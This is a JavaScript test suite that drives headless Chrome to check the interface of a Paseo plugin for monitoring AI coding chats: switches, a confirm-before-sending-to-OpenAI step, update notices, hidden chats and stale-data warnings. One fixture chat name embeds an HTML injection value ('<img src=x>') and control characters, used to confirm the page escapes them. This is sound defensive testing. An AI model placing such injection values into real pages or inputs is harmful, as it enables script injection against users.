  check('every switch is listed with a name, a state and words', await run(`[...document.querySelectorAll('.choice')].every(r => r.querySelector('b').textContent && r.querySelector('.ctx').textContent && document.getElementById(r.querySelector('[role=switch]').getAttribute('aria-labelledby')) === r.querySelector('b'))`) && await run(`document.querySelectorAll('.choice').length`) === 8 && await isOn('progress') && !await isOn('decide'))
  await run(`document.querySelector('${flip('explain')}').focus()`); await click(flip('explain')); await click(flip('explain'))
  check('a click asks once and keeps the focus', await sent() === '{"choose":{"name":"explain","isOn":true}}' && await run(`document.activeElement.dataset.role`) === 'choice:explain')
  await answered('choice:explain', 'sent'); await post(choosing({ explain: true })); await run('__step(5)'); check('it shows what the reading says', await isOn('explain') && await run(`document.activeElement.dataset.role`) === 'choice:explain')
  await click(flip('decide')); await answered('choice:decide', 'refused'); check('a refused one says why on its own row', await run(`[...document.querySelectorAll('.choice .state')].map(s => s.closest('.choice').querySelector('b').textContent + ': ' + s.textContent).join()`) === 'Allow or deny commands here: Could not change the settings file')
  check('Codex reviews wait for the team workflow', await isOff(flip('codexReview')) && (await text('#about-codexReview')).endsWith('Needs Team workflow.'))
  await post(choosing({ workflow: true })); await run('__step(5)'); check('and can be turned on with it', !await isOff(flip('codexReview')) && (await text('#about-codexReview')) === 'Sends your code to OpenAI.')
  await post(choosing({ codexReview: true })); await run('__step(5)'); check('one left on can always be turned off', !await isOff(flip('codexReview')))
  await post(choosing({}, false)); await run('__step(5)'); check('none can be used when the file cannot be written', await run(`[...document.querySelectorAll('.choice [role=switch]')].every(b => b.disabled)`) && (await text('#items .empty')).includes("can't be changed here"))
  const asking = patch => { const d = office(12); Object.assign(d.people[1], { canAskCodex: true, changedAt: 5, ...patch }); return d }, ask = '#card .second .check', back = '#card .second .back'
  await post(asking()); await run('__step(5)'); await run(`document.querySelector('#tabs [data-tab=team]').click(); __step(5); document.querySelector('#list [data-id=p1]').click(); __step(5)`); await sent()
  check('the card offers Codex', await text(ask) === 'Ask Codex' && await run(`document.querySelector('${back}').hidden`))
  await click(ask); check('the first click only says where the code goes', await sent() === '' && await text(ask) === 'Send to OpenAI' && (await text('#card .second span')).includes('sends them to OpenAI') && !await run(`document.querySelector('${back}').hidden`))
  await run(`document.querySelector('${ask}').dispatchEvent(new MouseEvent('click', { bubbles: true, detail: 2 })); __step(3)`); check('a double click is not a yes', await sent() === '')
  await run(`document.querySelector('${ask}').focus()`); const enter = autoRepeat => send('Input.dispatchKeyEvent', { type: 'keyDown', key: 'Enter', code: 'Enter', windowsVirtualKeyCode: 13, text: '\r', autoRepeat }); await enter(true); await enter(true); await send('Input.dispatchKeyEvent', { type: 'keyUp', key: 'Enter', code: 'Enter', windowsVirtualKeyCode: 13 }); await run('__step(3)'); check('nor is a held key', await sent() === '' && await text(ask) === 'Send to OpenAI')
  await click(back); check('it can be taken back', await sent() === '' && await text(ask) === 'Ask Codex')
  await click(ask); await click(ask); await click(ask); check('the second click asks, once', await sent() === '{"askCodex":"p1"}' && await isOff(ask))
  await answered('codex:p1', 'busy'); check('a busy one says so', (await text(ask)).startsWith('It is working')); await sent(); await click(ask); await click(ask); check('and can be asked again', await sent() === '{"askCodex":"p1"}')
  await answered('codex:p1', 'sent'); await post(asking({ canAskCodex: false })); await run('__step(5)'); check('then it says it was sent', await text(ask) === 'Sent')
  await post(asking()); await run('__step(5)'); check('and once it is offered anew, it can be asked anew', await text(ask) === 'Ask Codex' && !await isOff(ask))
  await post(asking({ changedAt: 9 })); await run('__step(5)'); check('a later edit can be asked about', await text(ask) === 'Ask Codex' && !await isOff(ask))
  await post(asking({ canAskCodex: false, changedAt: 9 })); await run('__step(5)'); check('nobody else is offered it', await run(`document.querySelector('#card .second').hidden`))
}

// A newer version is one quiet line, with words and a command that fit how the office was installed
async function checkUpdate(check) {
  const text = sel => run(`document.querySelector(${JSON.stringify(sel)})?.textContent || ''`), click = sel => run(`document.querySelector(${JSON.stringify(sel)}).click(); __step(10)`)
  const isShown = sel => run(`!!document.querySelector(${JSON.stringify(sel)})?.getClientRects().length`), shot = async name => (await sleep(300), fs.writeFileSync(path.join(out, name + '.png'), Buffer.from((await send('Page.captureScreenshot', { format: 'png' })).data, 'base64')))
  const size = (width, height) => send('Emulation.setDeviceMetricsOverride', { width, height, deviceScaleFactor: 2, mobile: false })
  const newer = (latest, extra) => ({ ...office(12), update: latest && { current: '0.2.0', latest, ...extra } }), shown = () => isShown('#update')
  await size(1400, 900); await open('#virtual'); await run('__step(2)'); await post(newer(null)); await run('__step(5)'); check('no version line while up to date', !(await shown()))
  await post(newer('0.3.0')); await run('__step(5)'); check('a newer version is mentioned', await shown() && await text('#update span') === 'Version 0.3.0 is out' && !await isShown('#update .cmd'))
  await click('#update .how'); check('how to update unfolds the command', await isShown('#update .cmd') && await text('#update code') === 'paseo plugin update ai-office || paseo plugin update agent-office')
  await click('#update .take'); for (let i = 0; i < 200 && !['Copied', 'Press ⌘C'].includes(await text('#update .take')); i++) await sleep(50); check('the command can be copied', ['Copied', 'Press ⌘C'].includes(await text('#update .take')))
  const clear = () => run(`(() => { const a = document.querySelector('#head').getBoundingClientRect(), b = document.querySelector('#side').getBoundingClientRect(); return (a.right <= b.left || a.bottom <= b.top) && b.height > 150 })()`)
  const list = "Paseo's list offers a version after Paseo has approved it. If this finds nothing new, it is not there yet."
  const either = 'paseo plugin update ai-office || paseo plugin update agent-office', one = 'paseo plugin update ai-office-2'
  const ways = [['git', one, 'Version 0.3.0 is out', '', one], ['list', one, 'Version 0.3.0 is out on GitHub', list, one],
    ['folder', one, 'Version 0.3.0 is out', 'This office runs from a folder on your computer. Get the new version there, for example with git pull, then reload the plugin in Paseo.', ''],
    ['unknown', '', 'Version 0.3.0 is out', "If you installed it from GitHub or Paseo's list, run this. From Paseo's list a version can come later.", either]]
  for (const [way, command, head, about, code] of ways) {
    await post(newer('0.3.0', { way, command })); await run('__step(5)')
    const words = await text('#update span') === head && await text('#update .about') === about && !!about === await isShown('#update .about')
    const run_ = code ? await text('#update code') === code && await text('#update .run') === 'Run this in a terminal:' && await isShown('#update code') && await isShown('#update .take') && await text('#update .take') === 'Copy' : !await isShown('#update code') && !await isShown('#update .take') && !await isShown('#update .run')
    check(`installed by ${way}: the line says how to get the new one`, words && run_)
    for (const [width, height] of [[1400, 900], [400, 800]]) { await size(width, height); await run('__step(5)'); check(`the ${way} notice leaves the needs alone at ${width}px`, await clear() && await run(`document.querySelectorAll('#items .item[data-person]').length === 4`)); await shot(`update-${way}-${width}`) }
    await size(1400, 900)
  }
  await click('#update .later'); await post(newer('0.3.0')); await run('__step(5)'); check('Not now hides it for that version', !(await shown()))
  await post(newer('0.4.0')); await run('__step(5)'); check('a still newer version is mentioned again', await shown() && !await isShown('#update .cmd'))
}

// What a chat outside Paseo asks can't be answered here, so its row says where
async function checkAskedElsewhere(check) {
  const data = office(12), [question, reply, inPaseo] = ['q1', 'r1', 'p1'].map(id => ({ ...data.needs.find(n => n.id === 'n7'), id, kind: id === 'q1' ? 'question' : 'reply', answer: 'none', options: [], agentId: id === 'p1' ? 'agent-7' : '', place: id === 'p1' ? null : { app: 'Terminal', folder: 'web' } }))
  await open('#virtual'); await run('__step(2)'); await post({ ...data, needs: [question, reply, inPaseo] }); await run('__step(10)')
  check('a question and a reply from outside Paseo say where to answer, one in Paseo does not', await run(`['q1', 'r1', 'p1'].map(id => document.querySelector('[data-id=' + id + '] .hint')?.textContent || '').join('|')`) === 'Answer it where it runs|Answer it where it runs|')
}

// Chats the "show" setting keeps out: a line in the head panel, a switch for each under the gear, and the way out of an empty office
async function checkShows(check) {
  const sent = async () => { await delivered(); return run(`__sent.splice(0).join(' ')`) }
  const text = sel => run(`document.querySelector(${JSON.stringify(sel)})?.textContent || ''`), click = sel => run(`document.querySelector(${JSON.stringify(sel)}).click(); __step(10)`)
  const isShown = sel => run(`!!document.querySelector(${JSON.stringify(sel)})?.getClientRects().length`), focused = () => run(`(() => { const a = document.activeElement; return [a.id, a.className, a.dataset.role, a.closest('[data-id]')?.dataset.id].map(x => x || '').join('|') })()`)
  const focus = sel => run(`document.querySelector(${JSON.stringify(sel)}).focus()`), answered = async (id, status) => { await post({ answered: { key: 'show:' + id, status } }); await run('__step(5)'); await sent() }
  const shot = async name => (await sleep(300), fs.writeFileSync(path.join(out, name + '.png'), Buffer.from((await send('Page.captureScreenshot', { format: 'png' })).data, 'base64')))
  const size = (width, height) => send('Emulation.setDeviceMetricsOverride', { width, height, deviceScaleFactor: 2, mobile: false })
  const row = (id, name, patch) => ({ id, name, project: 'demo', isOn: false, isHere: false, others: 0, canChange: true, ...patch })
  const long = 'إعادة ترتيب صفحة الأسعار\u202e\u0007 and a very long chat name that goes on <img src=x> and on until it has to wrap twice'
  const rows = () => [row('here', 'Sort demo', { isHere: true }), row('other', long, { project: 'shop', others: 2 }), row('on', 'Payments page', { isOn: true, others: 1, project: 'payments' })]
  const reading = (shows, patch) => ({ ...office(12), shows, ...patch }), flip = id => `[data-id="show:${id}"] [data-role=show]`
  const choices = { canChange: false, on: office(12).choices.on }, one = '#shows .one', many = '#shows .many'
  const start = async (data, width = 1400, height = 900) => { await size(width, height); await open('#virtual'); await run('__step(2)'); await recordRequests(); await post(data); await run('__step(10)'); await sent() }
  const next = async data => { await post(data); await run('__step(5)') }
  const night = async (data, width, height) => { await size(width, height); await visit(`http://127.0.0.1:${server.address().port}/?night#virtual`); await run('__step(2)'); await recordRequests(); await post(data); await run('__step(30)') }

  await start(office(12)); check('nothing about chats while none is hidden', !await isShown('#shows'))
  await next(reading(rows())); check('the head offers this chat and counts the hidden ones', await text(one) === 'Show this chat' && await text(many) === '2 chats hidden' && await text('#shows span') === '')
  await shot('shows-head-1400')
  await focus(one); await click(one); await click(one)
  check('Show asks once, says Showing… and keeps the focus', await sent() === '{"showChat":{"id":"here","isOn":true}}' && await text('#shows span') === 'Showing…' && await focused() === '|one||' && await text('#showsaid') === 'Sort demo: Showing…' && await run(`document.querySelector('${one}').getAttribute('aria-disabled')`) === 'true')
  await answered('here', 'sent'); check('it stays said until a reading shows it', await text('#shows span') === 'Showing…' && await sent() === '')
  await next(reading([row('here', 'Sort demo', { isHere: true, isOn: true }), ...rows().slice(1)]))
  check('then the same button hides it, quietly', await text(one) === 'Hide this chat' && await focused() === '|one hides||' && await text('#showsaid') === '' && await text(many) === '1 chat hidden' && await run(`getComputedStyle(document.querySelector('${one}')).color !== getComputedStyle(document.querySelector('#update .how')).color`))
  await click(one); check('Hide asks to hide', await sent() === '{"showChat":{"id":"here","isOn":false}}' && await text('#shows span') === 'Hiding…')
  await next(reading([row('here', 'Sort demo', { isHere: true, others: 3 }), ...rows().slice(1)])); check('what one click takes along is said beside it', await text('#shows span') === 'Also shows 3 other chats')
  await click(one); await sent()
  for (const [status, words] of [['refused', 'Could not change the settings file'], ['failed', 'Could not send. Try again'], ['gone', 'That chat has closed'], ['changed', 'Also shows 3 other chats now. Click again to go on']]) {
    await answered('here', status); check(`${status} says why`, await text('#shows span') === words && await text('#showsaid') === 'Sort demo: ' + words)
    if (status !== 'gone') { await click(one); check(`and ${status} can be clicked again`, await sent() === '{"showChat":{"id":"here","isOn":true}}') }
    else { await start(reading([row('here', 'Sort demo', { isHere: true, others: 3 }), ...rows().slice(1)])); await click(one); await sent() }
  }
  await start(reading(rows())); await click(one); await sent(); await answered('here', 'gone'); await next(reading(rows().slice(1)))
  check('a chat that closed is still said to have', await text('#showsaid') === 'That chat has closed' && !await isShown(one))
  await start(reading(rows())); await focus(one); await next(reading(rows().slice(1))); check('the focus of a button that went away moves along', await focused() === '|many||')
  await next(reading([])); check('and to the gear when the line is gone', await focused() === 'open-setup|||')
  await start(reading(rows().slice(0, 1), { choices })); await click(one)
  check('a file that cannot be written says so and sends nothing', await sent() === '' && await text('#shows span') === "Can't be changed here: check the settings file" && await run(`document.querySelector('${one}').getAttribute('aria-disabled')`) === 'true')
  await start(reading([row('beside', 'Other work', { isHere: true })], { selected: 's' })); check('with another chat picked, no button acts on the one beside the office', !await isShown(one) && await text('#shows .many') === '1 chat hidden')
  await start(reading([row('here', '', { isHere: true, canChange: false })])); await click(one)
  check('nor can a chat without a name', await sent() === '' && await text('#shows span') === 'Give it a title first')

  // The list under the gear
  await start(reading(rows())); await click(many)
  check('the count opens the chats, on the first hidden one', await run(`document.querySelector('#tabs') && !document.querySelector('#body').hidden && !!document.querySelector('#chats')`) && await focused() === '|alerts|show|show:here')
  check('the chats sit between the switches and the setup check', await run(`[...document.querySelectorAll('#items h2')].map(h => h.textContent).join()`) === 'Settings,Chats,Check setup')
  const listed = () => run(`[...document.querySelectorAll('[data-id^="show:"]')].map(r => r.dataset.id.slice(5) + ':' + r.querySelector('[role=switch]').getAttribute('aria-checked')).join()`)
  check('one switch a chat, named and in order', await listed() === 'here:false,other:false,on:true' && await run(`[...document.querySelectorAll('[data-id^="show:"] [role=switch]')].every(s => document.getElementById(s.getAttribute('aria-labelledby'))?.textContent && document.getElementById(s.getAttribute('aria-describedby')))`))
  const name = await text('[data-id="show:other"] b'), about = id => text(`[data-id="show:${id}"] .ctx`)
  check('a name is plain text without control characters', name === long.replace(/[\u0007\u202e]/g, '') && await run(`!document.querySelector('#items img')`))
  check('and each says what goes along', await about('here') === 'demo' && await about('other') === 'shop · Also shows 2 other chats' && await about('on') === 'payments · Also hides 1 other chat')
  await shot('shows-gear-1400'); await sent()
  await focus(flip('other')); await click(flip('other')); await click(flip('other'))
  check('a switch asks once and keeps the focus', await sent() === '{"showChat":{"id":"other","isOn":true}}' && await focused() === '|alerts|show|show:other' && await text('[data-id="show:other"] .state') === 'Showing…')
  const moved = rows(); moved[1].isOn = true; await next(reading([moved[1], moved[0], moved[2]]))
  check('a flipped row keeps its place and the focus', await listed() === 'here:false,other:true,on:true' && await focused() === '|alerts|show|show:other')
  await next(reading([moved[0], moved[2]])); check('a row that went leaves the focus on a switch', await focused() === '|alerts|show|show:here')
  await next(reading([])); check('and with none left the focus goes to the gear', await focused() === 'open-setup|||' && !await isShown('#chats'))
  await start(reading(rows(), { choices })); await click(many); await sent(); await click(flip('here'))
  check('no switch works while the file cannot be written', await sent() === '' && await run(`[...document.querySelectorAll('[data-id^="show:"] [role=switch]')].every(s => s.getAttribute('aria-disabled') === 'true')`) && await text('[data-id="show:here"] .state') === "Can't be changed here: check the settings file")
  await start(reading(rows())); await click(many); await next({ error: 'the plugin stopped' }); await sent(); await click(flip('here')); await click(one)
  check('nothing is asked on a stale reading', await sent() === '' && await run(`['${one}', '${flip('here')}'].every(sel => document.querySelector(sel).getAttribute('aria-disabled') === 'true')`))

  // The empty offices
  const hidden = (selected, shows, patch) => reading(shows, { selected, isHidden: true, people: [], needs: [], warnings: [], ...patch })
  const empty = () => text('#items .empty'), here = '#items [data-role=show-here]'
  await start(hidden('here', rows()))
  check('a hidden chat offers to be shown', await empty() === 'This chat is hidden. Choose Everyone at the top left for the other chats.' && await text(here) === 'Show this chat' && await text('#title') === 'This chat is hidden')
  await shot('shows-hidden-one-1400')
  await focus(here); await click(here); await click(here)
  check('its button asks once and says Showing…', await sent() === '{"showChat":{"id":"here","isOn":true}}' && await text(here) === 'Showing…' && await focused() === '|act|show-here|')
  await answered('here', 'refused'); check('or why not', await empty() !== '' && (await run(`document.querySelector('#items').textContent`)).includes('Could not change the settings file'))
  await click(here); await sent(); await next(reading([row('here', 'Sort demo', { isHere: true, isOn: true })], { selected: 'here' }))
  check('once shown the head line takes the focus', await focused() === '|one hides||' && !await isShown(here))
  await start(hidden('all', rows())); check('an office with all hidden offers the list', await empty() === 'Every chat is hidden.' && await text(here) === 'See hidden chats' && await text('#title') === 'All chats are hidden')
  await shot('shows-hidden-all-1400')
  await click(here); check('which opens on the first of them', await sent() === '{"setup":true}' && await focused() === '|alerts|show|show:here')
  await start(hidden('here', rows(), { choices }))
  check('only a file that cannot be written sends you to it', await empty() === `This chat is hidden. The settings file can't be changed here: edit its "show" list to see it. Choose Everyone at the top left for the other chats.` && !await isShown(here))
  await start(hidden('here', [row('here', '', { isHere: true, canChange: false })])); check('no button for a chat without a name', !await isShown(here))
  await start(hidden('here', rows(), { isList: true }))
  check('the list view offers it too', await text('#nobody [data-role=show-here]') === 'Show this chat')
  await focus('#nobody [data-role=show-here]'); await click('#nobody [data-role=show-here]')
  check('and says Showing… there', await sent() === '{"showChat":{"id":"here","isOn":true}}' && await text('#nobody [data-role=show-here]') === 'Showing…' && await focused() === '|act|show-here|')
  await next(reading([row('here', 'Sort demo', { isHere: true, isOn: true })], { isList: true, selected: 'here' })); check('and hands the focus on there too', await focused() === '|one hides||')

  // Room
  const clear = () => run(`(() => { const a = document.querySelector('#head').getBoundingClientRect(), b = document.querySelector('#side').getBoundingClientRect(); return (a.right <= b.left || a.bottom <= b.top) && b.height > 150 && document.documentElement.scrollWidth <= innerWidth })()`)
  for (const [width, height] of [[1400, 900], [400, 800]]) {
    await start(reading([row('here', 'Sort demo', { isHere: true, others: 2 }), ...rows().slice(1)]), width, height); check(`the head line leaves the needs alone at ${width}px`, await clear() && await run(`document.querySelectorAll('#items .item[data-person]').length === 4`)); await shot('shows-head-others-' + width)
    await click(many); check(`a long name fits its row at ${width}px`, await run(`[...document.querySelectorAll('[data-id^="show:"]')].every(r => r.scrollWidth <= r.clientWidth) && document.documentElement.scrollWidth <= ${width}`)); await shot('shows-gear-' + width)
    await night(reading(rows()), width, height); await click(many); await shot('shows-gear-night-' + width)
    await start(hidden('here', rows()), width, height); await shot('shows-hidden-one-' + width); await start(hidden('all', rows()), width, height); await shot('shows-hidden-all-' + width)
    await start(reading(rows(), { isList: true }), width, height); await shot('shows-list-' + width); await start(hidden('all', rows(), { isList: true }), width, height); await shot('shows-list-hidden-' + width)
  }
  await night(reading(rows()), 1400, 900); await shot('shows-head-night')
  await size(1400, 900)
}

// Old news looks old and sends nothing, and a doubt about somebody is said
async function checkStale(check) {
  const sent = async () => { await delivered(); return run(`__sent.splice(0).join(' ')`) }
  const text = sel => run(`document.querySelector(${JSON.stringify(sel)})?.textContent || ''`), isOff = sel => run(`document.querySelector(${JSON.stringify(sel)})?.disabled === true`)
  const click = sel => run(`document.querySelector(${JSON.stringify(sel)}).click(); __step(5)`), isStale = () => run(`!document.querySelector('#stale').hidden && document.body.classList.contains('stale')`)
  const wait = seconds => run(`__step(${seconds}, 1000); __timers(); __step(3)`), hide = hidden => run(`Object.defineProperty(document, 'hidden', { configurable: true, get: () => ${hidden} }); document.dispatchEvent(new Event('visibilitychange'))`)
  const fixable = () => { const d = office(12); Object.assign(d.prs[2], { fix: 'checks' }); d.needs[3].canDismiss = true; Object.assign(d.people[1], { canAskCheck: true }); return d }
  const option = '[data-id=n3] .opts button', reply = '[data-id=n7] .reply button'
  await open('#virtual'); await run('__step(2)'); await recordRequests(); await post(fixable()); await run('__step(30)'); await sent()
  await wait(14); check('a fresh reading is not called old', !await isStale())
  await post({ error: 'the plugin stopped' }); await run('__step(3)')
  check('after an error the page says when it last read', await isStale() && /^Last read \d+s ago\. What you see may have changed\.$/.test(await text('#stale')))
  check('and nothing can be sent', await isOff(option) && await isOff(reply) && await isOff('[data-id=n7] .drop') && await isOff('#alerts'))
  await sent(); await run(`document.querySelector('[data-id=n7] input').value = 'yes'; document.querySelector('[data-id=n7] input').dispatchEvent(new KeyboardEvent('keydown', { key: 'Enter', bubbles: true }))`)
  check('not even by Enter in a reply box', (await sent()) === '')
  await click('[data-id=n4]'); check('a chat can still be opened', (await sent()) === '{"open":"agent-4"}')
  await click('#tabs [data-tab=prs]'); check('a pull request cannot be asked to be fixed', await isOff('#items .check'))
  await click('#tabs [data-tab=team]'); await click('#list [data-id=p1]'); check('nor a check asked for', await isOff('#card .check'))
  await click('#card .close'); await post(fixable()); await run('__step(10)'); await click('#tabs [data-tab=needs]'); await run('__step(30)')
  check('the next reading turns it all back on', !await isStale() && !await isOff(option) && !await isOff('#alerts'))
  await wait(16); check('15 s without a reading says so too', await isStale() && await isOff(option))
  await wait(120); check('in minutes after a while', (await text('#stale span')) === 'Last read 2m ago.')
  await post(fixable()); await hide(true); await wait(60); await hide(false); await run('__timers(); __step(3)')
  check('a page just seen again is given 2 s', !await isStale())
  await wait(3); check('and then says so', await isStale())
  await post(fixable()); const doubted = office(12)
  Object.assign(doubted.people[1], { isUnreadable: true, doubt: 'missing', status: 'idle', now: null, lastAction: null, blocker: null })
  Object.assign(doubted.people[2], { isUnreadable: true, doubt: 'format', status: 'idle', now: null, blocker: null })
  Object.assign(doubted.people[9], { doubt: 'state', blocker: null }); Object.assign(doubted.people[10], { isUnreadable: true, doubt: 'failed', status: 'idle', now: null, blocker: null })
  Object.assign(doubted.people[11], { doubt: 'paseo' })
  Object.assign(doubted.prs[1], { isStale: true, readAt: doubted.now - 5 * 60000 })
  await post(doubted); await run('__step(10)'); await click('#tabs [data-tab=team]')
  const row = i => text(`#list [data-id=p${i}]`)
  check('a missing log is said', (await row(1)).includes("Log not found") && (await row(1)).includes("The office can't find this chat's log"))
  check('an unknown log format names Claude Code, not Codex', (await row(2)).includes("This Claude Code version writes a log the office can't read yet"))
  check('a log that failed is said', (await row(10)).includes("The office could not read this chat's log"))
  check('an unknown state keeps the step and says the doubt', (await row(9)).includes('Editing file_9.js · It reports a state'))
  check('and so does Paseo not answering', (await row(11)).includes('Paseo is not answering, so this may be old'))
  await click('#tabs [data-tab=prs]'); check('a pull request GitHub did not answer about says how old it is', (await text('[data-id="https://github.com/demo/demo/pull/102"] .same')) === 'GitHub did not answer. Last read 5m ago')
}

// What a review found: each of these went wrong once
async function checkReview(check) {
  const sent = async () => { await delivered(); return run(`__sent.splice(0).join(' ')`) }
  const key = async (name, code = '', more = {}) => { await send('Input.dispatchKeyEvent', { type: 'keyDown', key: name, code, ...more }); await run('__step(3)'); await send('Input.dispatchKeyEvent', { type: 'keyUp', key: name, code }) }
  const text = sel => run(`document.querySelector(${JSON.stringify(sel)})?.textContent || ''`), click = sel => run(`document.querySelector(${JSON.stringify(sel)}).click(); __step(10)`)
  const isCardOpen = () => run(`!document.querySelector('#card').hidden`), isListed = () => run(`document.body.classList.contains('listed')`), focus = sel => run(`document.querySelector(${JSON.stringify(sel)}).focus(); __step(3)`)
  const size = (width, height) => send('Emulation.setDeviceMetricsOverride', { width, height, deviceScaleFactor: 1, mobile: false })
  // The demo requests name a cart too
  const listed = () => { const d = projects(); return { ...d, people: d.people.map(p => ({ ...p, recall: null })), isList: true } }
  const start = async data => { await open('#virtual'); await run('__step(2)'); await recordRequests(); if (data) { await post(data); await run('__step(30)') } await sent() }
  const shown = () => run(`[...document.querySelectorAll('#groups li:not([hidden]) > button')].filter(b => b.offsetParent).map(b => b.dataset.id).join()`)
  const top = sel => run(`document.querySelector(${JSON.stringify(sel)}).getBoundingClientRect().top`)
  // Headless Chrome only calls a page focused after real input, and a row is held only in a focused one
  await send('Emulation.setFocusEmulationEnabled', { enabled: true })
  await size(1400, 900)
  // The page follows the hour even when the list is all it ever shows
  await visit(`http://127.0.0.1:${server.address().port}/?night#virtual`); await run('__step(2)'); await post(listed()); await run('__step(10)')
  check('a page opened in the list at night is dark', await run(`document.body.classList.contains('night')`))
  // Before the first reading
  await start(); await click('#switch'); await post(projects()); await run('__step(10)')
  check('List pressed before the first reading is not undone by it', await isListed())
  await start(); await key('v', 'KeyV'); await key('v', 'KeyV'); await post(listed()); await run('__step(10)')
  check('nor is going back to the office', !await isListed())
  // The card under the list on a small screen, with the focus held on a row
  for (const [width, height] of [[400, 800], [800, 900]]) {
    await size(width, height); await start(listed()); await focus('#groups [data-id=p11]'); await key(' ', 'Space', { windowsVirtualKeyCode: 32, text: ' ' }); await run('__step(10)'); await run('window.__painted()')
    check(`the open card covers no row at ${width}px`, await run(`(() => { const [rows, card, row, scroll] = ['#rows', '#card', '#groups [data-id=p11]', '#scroll'].map(q => document.querySelector(q).getBoundingClientRect()); return rows.bottom <= card.top && row.top >= scroll.top - 1 && row.bottom <= scroll.bottom + 1 && document.activeElement.dataset.id === 'p11' })()`))
  }
  await size(400, 800); await start(listed()); await focus('#groups [data-id=p3]'); const was = await top('#rows')
  await post({ ...listed(), update: { current: '0.5.0', latest: '0.6.0' } }); await run('__step(5); window.__painted()')
  check('a taller header waits while a row is held', await top('#rows') === was)
  await run(`document.activeElement.blur()`); await sleep(100); await run('window.__painted()')
  check('and takes its room once the rows are left', await top('#rows') > was)
  await size(1400, 900)
  // A filter and held rows
  await start(listed()); await run(`const f = document.querySelector('#find'); f.value = 'cart'; f.dispatchEvent(new Event('input'))`); await focus('#groups [data-id=p9]')
  const at = await top('#groups [data-id=p9]'), renamed = listed(); renamed.people[1].task = 'Something else'; renamed.people[3].task = 'Cart review'
  renamed.people.push({ ...renamed.people[1], id: 'late', name: 'Late cart', session: 'p8' }, { ...renamed.people[1], id: 'none', name: 'Unrelated', session: 'p8', checkout: null }); renamed.people.at(-2).task = 'cart too'
  await post(renamed); await run('__step(5)')
  check('a filtered list does not move under you, and new rows are still filtered', await shown() === 'p1,p9,late' && await top('#groups [data-id=p9]') === at)
  await run(`const g = document.querySelector('#find'); g.value = 'cart '; g.dispatchEvent(new Event('input')); g.value = 'review'; g.dispatchEvent(new Event('input'))`)
  check('new words filter every row again', await shown() === 'p3,p11')
  await focus('#groups [data-id=p3]'); await key('Escape', 'Escape')
  check('and Esc on a held row shows everyone again', (await shown()).split(',').length === 15)
  // Held only while the page has the focus
  await start(listed()); await focus('#groups [data-id=p9]'); await run(`document.hasFocus = () => false`)
  const longer = () => { const d = listed(); d.people[11].status = 'waiting'; d.needs.push({ ...d.needs[0], id: 'late', person: 'p11', at: d.now - 3600000 }); return d }
  await post(longer()); await run('__step(5)')
  check('a row in a page without the focus is not held', await run(`document.querySelector('#groups button').dataset.id`) === 'p8')
  // A held Enter
  const enter = { windowsVirtualKeyCode: 13, text: '\r' }
  await start(listed()); await focus('#groups [data-id=p4]'); await key('Enter', 'Enter', enter); await key('Enter', 'Enter', { ...enter, autoRepeat: true })
  check('a held Enter does not close the card it opened', await isCardOpen())
  // Shortcuts and composing are not ours
  await key('Escape', 'Escape', { modifiers: 2 }); await key('Escape', 'Escape', { modifiers: 4 }); await run(`dispatchEvent(new KeyboardEvent('keydown', { key: 'Escape', isComposing: true }))`)
  check('Escape with a modifier or while composing does nothing', await isCardOpen())
  await start(office(12)); await run(`const i = document.querySelector('[data-id=n7] input'); i.focus(); i.value = 'yes'; for (const extra of [{ ctrlKey: true }, { metaKey: true }, { altKey: true }]) i.dispatchEvent(new KeyboardEvent('keydown', { key: 'Enter', bubbles: true, ...extra })); i.dispatchEvent(new KeyboardEvent('keydown', { key: 'Escape', bubbles: true, isComposing: true }))`)
  check('nor in the reply box', (await sent()) === '' && await run(`document.activeElement.tagName`) === 'INPUT')
  // The card asked for elsewhere
  const elsewhere = () => { const d = office(12); d.selected = 's'; d.people = d.people.filter(p => p.id !== 'p3'); return d }
  await start(elsewhere()); await click('[data-id=n3] .go'); await key('x', 'KeyX'); await post(office(12)); await run('__step(10)')
  check('typing forgets the card asked for', !await isCardOpen())
  await start(elsewhere()); await click('[data-id=n3] .go'); await post({ error: 'the plugin stopped' }); await post(office(12)); await run('__step(10)')
  check('and so does a failed reading', !await isCardOpen())
  // Links just after the rows moved
  const tap = sel => run(`document.querySelector(${JSON.stringify(sel)}).dispatchEvent(new MouseEvent('click', { detail: 1, bubbles: true })); __step(1)`)
  await start(office(12)); await run('__step(30)'); const gone = office(12); gone.needs.shift(); await post(gone); await run('__step(1)'); await sent()
  await tap('[data-id=n4]'); await tap('[data-id=n7] .go')
  check('no chat is opened by rows that just moved', (await sent()) === '')
  await run('__step(30)'); await tap('[data-id=n7] .go'); check('and it is once they rest', (await sent()) === '{"open":"agent-7"}')
  // A fold heading keeps the focus when rows come above it
  await start(office(12)); await run(`[...document.querySelectorAll('#items .group')].at(-1).focus()`); const heading = await run(`document.activeElement.textContent`)
  const more = office(12); more.needs.push({ ...more.needs[0], id: 'extra', person: 'p1' }); await post(more); await run('__step(5)')
  check('a fold heading keeps the focus', await run(`document.activeElement.textContent`) === heading && await run(`document.activeElement.classList.contains('group')`))
  // Nobody, under the rows
  await start({ ...listed(), people: [], needs: [] })
  check('what is said about the rows comes after them', await run(`document.querySelector('#groups').getBoundingClientRect().bottom <= document.querySelector('#nobody').getBoundingClientRect().top`))
  // A demo takes no real answers and shows its own setup
  await start({ ...office(0), isList: true }); await click('#open-setup'); await click('#nobody .act'); await run('__step(10)')
  check('the demo shows its own setup', (await text('#items')).includes('gh is not signed in'))
  await post({ setup: { rows: [{ id: 'x', state: 'ok', title: 'Real', found: 'real machine', fix: '' }] } }); await run('__step(3)')
  check('and takes no real setup answer', !(await text('#items')).includes('real machine'))
  await click('#tabs [data-tab=today]'); await post({ report: { text: 'the real day' } }); await run('__step(3)')
  check('nor a real day', !(await text('#items')).includes('the real day'))
  await size(1400, 900); await send('Emulation.setFocusEmulationEnabled', { enabled: false })
}

// Branches on people, and the Worktrees tab: asked for only on a click, drawn as text, never run
async function checkTrees(check) {
  const sent = async () => { await delivered(); return run(`__sent.splice(0).join(' ')`) }
  const text = sel => run(`document.querySelector(${JSON.stringify(sel)})?.textContent || ''`), click = sel => run(`document.querySelector(${JSON.stringify(sel)}).click(); __step(5)`)
  const rows = () => run(`[...document.querySelectorAll('#items .tree')].map(r => r.dataset.id).join()`), tab = '#tabs [data-tab=worktrees]'
  const size = (width, height, scale = 1) => send('Emulation.setDeviceMetricsOverride', { width, height, deviceScaleFactor: scale, mobile: false })
  const shot = async name => (await sleep(300), fs.writeFileSync(path.join(out, name + '.png'), Buffer.from((await send('Page.captureScreenshot', { format: 'png' })).data, 'base64')))
